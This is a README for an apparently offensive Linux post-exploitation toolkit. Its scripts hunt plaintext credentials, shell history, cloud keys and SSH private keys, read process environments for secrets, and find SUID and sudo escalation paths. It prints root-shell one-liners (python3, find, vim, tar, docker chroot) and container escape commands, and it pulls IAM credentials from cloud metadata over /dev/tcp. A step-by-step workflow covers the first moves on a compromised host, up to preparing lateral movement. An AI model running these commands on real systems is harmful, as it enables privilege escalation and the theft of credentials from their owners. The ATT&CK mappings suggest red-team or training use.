# postex/

Post-exploitation enumeration on Linux using `/proc`, `find`, `grep`, and `stat`. No linpeas, no pspy, no external tools.

---

## Scripts

### `suid_check.sh` — SUID/SGID binary finder

**ATT&CK:** T1548.001 — Abuse Elevation Control: Setuid and Setgid

Finds all SUID and SGID binaries on the system and flags those matching a hardcoded GTFOBins list — binaries known to allow privilege escalation when misconfigured.

```bash
# Full scan
bash suid_check.sh

# GTFOBins matches only
bash suid_check.sh -g

# Limit search scope
bash suid_check.sh -p /usr/bin
```

**Output:**
```
[*] Searching for SUID/SGID binaries in /
[+] SUID: /usr/bin/chfn
[+] SUID: /usr/bin/mount
[!] GTFOBin SUID: /usr/bin/find
[!] GTFOBin SUID: /usr/bin/python3
[*] Done — GTFOBins reference: https://gtfobins.github.io
```

**Color coding:** Red `[!]` = GTFOBins match (immediate escalation vector). Green `[+]` = SUID binary, not in the known list — worth manual review.

**How it works:**

```bash
find / \( -perm -4000 -o -perm -2000 \) -type f 2>/dev/null
```

`-perm -4000` matches SUID; `-perm -2000` matches SGID. Results are piped through a function that compares each `basename` against a hardcoded array of GTFOBins entries.

---

### `cred_hunt.sh` — Credential file hunter

**ATT&CK:** T1552.001 — Unsecured Credentials: Credentials in Files

Searches for plaintext credentials across the filesystem. Covers shell history, cloud provider credential files, and `grep` patterns across text files in configurable paths.

```bash
# Default scan (searches /home, /root, /var/www, /opt, /etc, /tmp)
bash cred_hunt.sh

# Focus on a web app directory
bash cred_hunt.sh -p /var/www/html -e php,env,conf

# Custom pattern
bash cred_hunt.sh -P "DB_PASS|DATABASE_URL|SECRET_KEY"
```

**Output:**
```
[*] Shell history files:
[!] /home/alice/.bash_history
    curl -u admin:SuperS3cr3t http://internal-api/

[*] Cloud & tool credential files:
[!] Found: /home/alice/.aws/credentials

[*] Grepping files for credential patterns:
[+] /var/www/html/.env
    DB_PASSWORD=mysecretpass
    API_KEY=sk-live-abc123
```

**Sections covered:**

| Section | What it checks |
|---------|---------------|
| Shell history | `.bash_history`, `.zsh_history` for all users |
| Cloud credentials | `.aws/credentials`, `.azure/`, `.docker/config.json`, `.git-credentials`, `.netrc` |
| File grep | Text files in search paths, filtered by grep pattern |

---

### `proc_enum.sh` — Process enumerator via /proc

**ATT&CK:** T1057 — Process Discovery

Lists running processes by reading `/proc/$pid/cmdline` directly — no `ps`, no `top`. Useful in hardened environments where standard process enumeration tools are removed or restricted.

```bash
# List all processes
bash proc_enum.sh

# Filter by user
bash proc_enum.sh -u www-data

# Filter by keyword in command line
bash proc_enum.sh -k python

# Show environment variables with credential-related keys
bash proc_enum.sh -u root -e
```

**Output:**
```
[*] Enumerating processes via /proc

PID      USER            COMMAND
---      ----            -------
1        root            /sbin/init
423      www-data        /usr/sbin/apache2 -k start
891      alice           python3 /opt/app/server.py --port 8080
```

**Color coding:** Red = root-owned, Yellow = nobody/daemon, Green = regular user.

**How it works:**

```bash
tr '\0' ' ' < /proc/$pid/cmdline   # null-delimited args → space-separated string
stat -c '%U' /proc/$pid            # resolve UID to username via stat
```

The `-e` flag additionally reads `/proc/$pid/environ`, filtering for variables likely to contain secrets (`password`, `token`, `key`, etc.).

---

### `ssh_harvest.sh` — SSH artifact harvester

**ATT&CK:** T1552.004 — Unsecured Credentials: Private Keys

Locates SSH private keys, `authorized_keys`, `known_hosts`, and SSH config files. Distinguishes between encrypted and unencrypted private keys and detects hashed `known_hosts`.

```bash
# Full harvest
bash ssh_harvest.sh

# Paths only, no content preview
bash ssh_harvest.sh -q

# Custom search paths
bash ssh_harvest.sh -p /home -p /var/www
```

**Output:**
```
[!] Private keys:
[!] /home/alice/.ssh/id_rsa (unencrypted)
    -----BEGIN RSA PRIVATE KEY-----
    [...]

[~] /home/bob/.ssh/id_ed25519 (encrypted — needs passphrase)

[+] authorized_keys:
[+] /home/alice/.ssh/authorized_keys (2 entries)

[+] known_hosts:
[+] /home/alice/.ssh/known_hosts (5 entries)
    192.168.56.10
    gitlab.corp.internal

[*] SSH config files:
[+] /home/alice/.ssh/config
    Host bastion
    User alice
    IdentityFile ~/.ssh/id_rsa
```

---

### `sysinfo.sh` — System situational awareness

**ATT&CK:** T1082 — System Information Discovery

One-shot overview of the system state. Run this first on any new shell. Surfaces identity, domain membership, active sessions, network interfaces, routes, listening ports, known AV/EDR processes, and a brief sudo summary — everything needed to decide next steps.

```bash
# Full scan
bash sysinfo.sh

# Save to file
bash sysinfo.sh -o /tmp/.si

# Quiet mode (machine-parseable)
bash sysinfo.sh -q | tee /tmp/.si
```

**Output:**
```
════════════════════════════════════════
  SYSINFO — 2024-11-15 14:32:01
════════════════════════════════════════

[*] Identity
    User     : uid=1000(alice) gid=1000(alice) groups=1000(alice),27(sudo)
    Hostname : web01
    OS       : Ubuntu 22.04.3 LTS
    Kernel   : 5.15.0-91-generic
    Domain   : corp.local
    [!] Container environment detected — run container_check.sh

[*] Active sessions
    alice    pts/0        2024-11-15 14:30 (10.10.10.5)

[*] Network interfaces
    eth0    10.10.10.50/24
    eth1    172.16.0.10/16

[*] Listening ports (TCP/UDP)
    LISTEN  0.0.0.0:22    sshd
    LISTEN  0.0.0.0:8080  python3

[*] AV / EDR processes
    [!] falcon-sensor (pid 812)

[*] Sudo rights
    [!] NOPASSWD entries found — run sudo_enum.sh
```

**How it works:**

Network interfaces are read from `/proc/net/fib_trie` (native — no `ip`/`ifconfig`). Listening ports from `/proc/net/tcp` when `ss`/`netstat` are absent. AV/EDR detection compares process names in `/proc/*/comm` against a hardcoded list of 30+ known security tools. Domain membership is detected from `/etc/sssd/sssd.conf`, `/etc/krb5.conf`, or `/etc/resolv.conf` in that order.

**Workflow — first 60 seconds on a new Linux box:**
```bash
bash sysinfo.sh | tee /tmp/.si     # 1. Situational awareness
bash sudo_enum.sh                   # 2. Quick privesc check
bash container_check.sh             # 3. If container was flagged
bash cred_hunt.sh                   # 4. Credential hunting
bash ssh_harvest.sh -q              # 5. Lateral movement prep
```

---

### `sudo_enum.sh` — sudo escalation path enumerator

**ATT&CK:** T1548.003 — Abuse Elevation Control Mechanism: Sudo and Sudo Caching

Parses `sudo -l` output and cross-references against a hardcoded GTFOBins sudo list (40+ binaries). Flags NOPASSWD entries and prints the escalation one-liner directly below each match.

```bash
# Check current user
bash sudo_enum.sh

# Check a specific user (requires root)
bash sudo_enum.sh -u www-data

# Check all users in /etc/passwd (requires root)
bash sudo_enum.sh -a
```

**Output:**
```
[*] sudo rights for: www-data
[!] GTFOBin: /usr/bin/python3 [NOPASSWD — NO CRED NEEDED]
    └─ Escalate: sudo python3 -c "import os; os.system(\"/bin/bash\")"
[~] NOPASSWD (not in GTFOBins): /usr/bin/service
    [-] No other GTFOBins found
[!] NOPASSWD entries present — no password required for flagged commands
```

**GTFOBins escalation quick reference (top entries):**

| Binary | One-liner |
|--------|-----------|
| `python3` | `sudo python3 -c "import os; os.system('/bin/bash')"` |
| `find` | `sudo find . -exec /bin/bash \; -quit` |
| `vim` | `sudo vim -c ":!bash"` |
| `awk` | `sudo awk 'BEGIN {system("/bin/bash")}'` |
| `docker` | `sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh` |
| `tar` | `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash` |

**How it works:**

`sudo -l -n` (non-interactive) retrieves the sudo rules without prompting for a password. Each allowed command path has its `basename` extracted and compared against a `declare -A GTFO_SUDO` associative array mapping binary names to escalation one-liners. Wildcard (`*`) rules are flagged separately for manual review.

---

### `container_check.sh` — Container and cloud environment detection

**ATT&CK:** T1610 — Deploy Container / T1552.005 — Cloud Instance Metadata API

Detects Docker/LXC/K8s/Podman environments, checks for escape vectors (privileged mode, Docker socket, writable cgroups, sensitive bind mounts), and queries cloud metadata endpoints for IAM credentials using raw HTTP over `/dev/tcp/`.

```bash
# Full check (container + cloud)
bash container_check.sh

# Cloud metadata only
bash container_check.sh -m

# Container escape vectors only
bash container_check.sh -c
```

**Output:**
```
[*] Container detection
[!] Docker: /.dockerenv present
[!] cgroup indicates: docker

[*] Escape vectors
[!] CRITICAL: /var/run/docker.sock is accessible
    Escape: docker run -v /:/mnt --rm -it alpine chroot /mnt sh
[-] CapEff=00000000002004fb (not privileged)

[*] Cloud metadata endpoints
[!] AWS IMDSv1 — IAM role: ec2-s3-readonly
[!] AWS credentials:
    "AccessKeyId" : "ASIAXXX..."
    "SecretAccessKey" : "abc123..."
    "Token" : "IQoJb3..."
```

**Escape vector severity:**

| Vector | Severity | Escape method |
|--------|----------|---------------|
| Docker socket accessible | Critical | Mount host FS via API |
| Privileged mode (CapEff high) | Critical | `nsenter --mount=/proc/1/ns/mnt` |
| Writable cgroup.procs | High | runc escape via notify_on_release |
| Sensitive bind mounts | High | Direct host filesystem access |
| K8s SA token present | Medium | RBAC lateral movement |

**How it works:**

Cloud metadata is queried via raw HTTP over `/dev/tcp/169.254.169.254/80` — no curl required. The `CapEff` bitmask from `/proc/self/status` determines privileged mode (values above ~1 billion indicate near-full capabilities). The connection is wrapped in `timeout 1` so the script completes instantly on non-cloud systems.

**What each artifact reveals:**

| File | Intel |
|------|-------|
| Private key (unencrypted) | Direct lateral movement to any host with matching `authorized_keys` |
| Private key (encrypted) | Offline crack attempt with `ssh2john` + hashcat |
| `authorized_keys` | What identities can log into this account |
| `known_hosts` (plain) | Hosts this machine has connected to — pivot targets |
| `known_hosts` (hashed) | Query with `ssh-keygen -F <host>` to confirm specific targets |
| SSH config | Aliases, jump hosts, non-standard ports, key assignments |
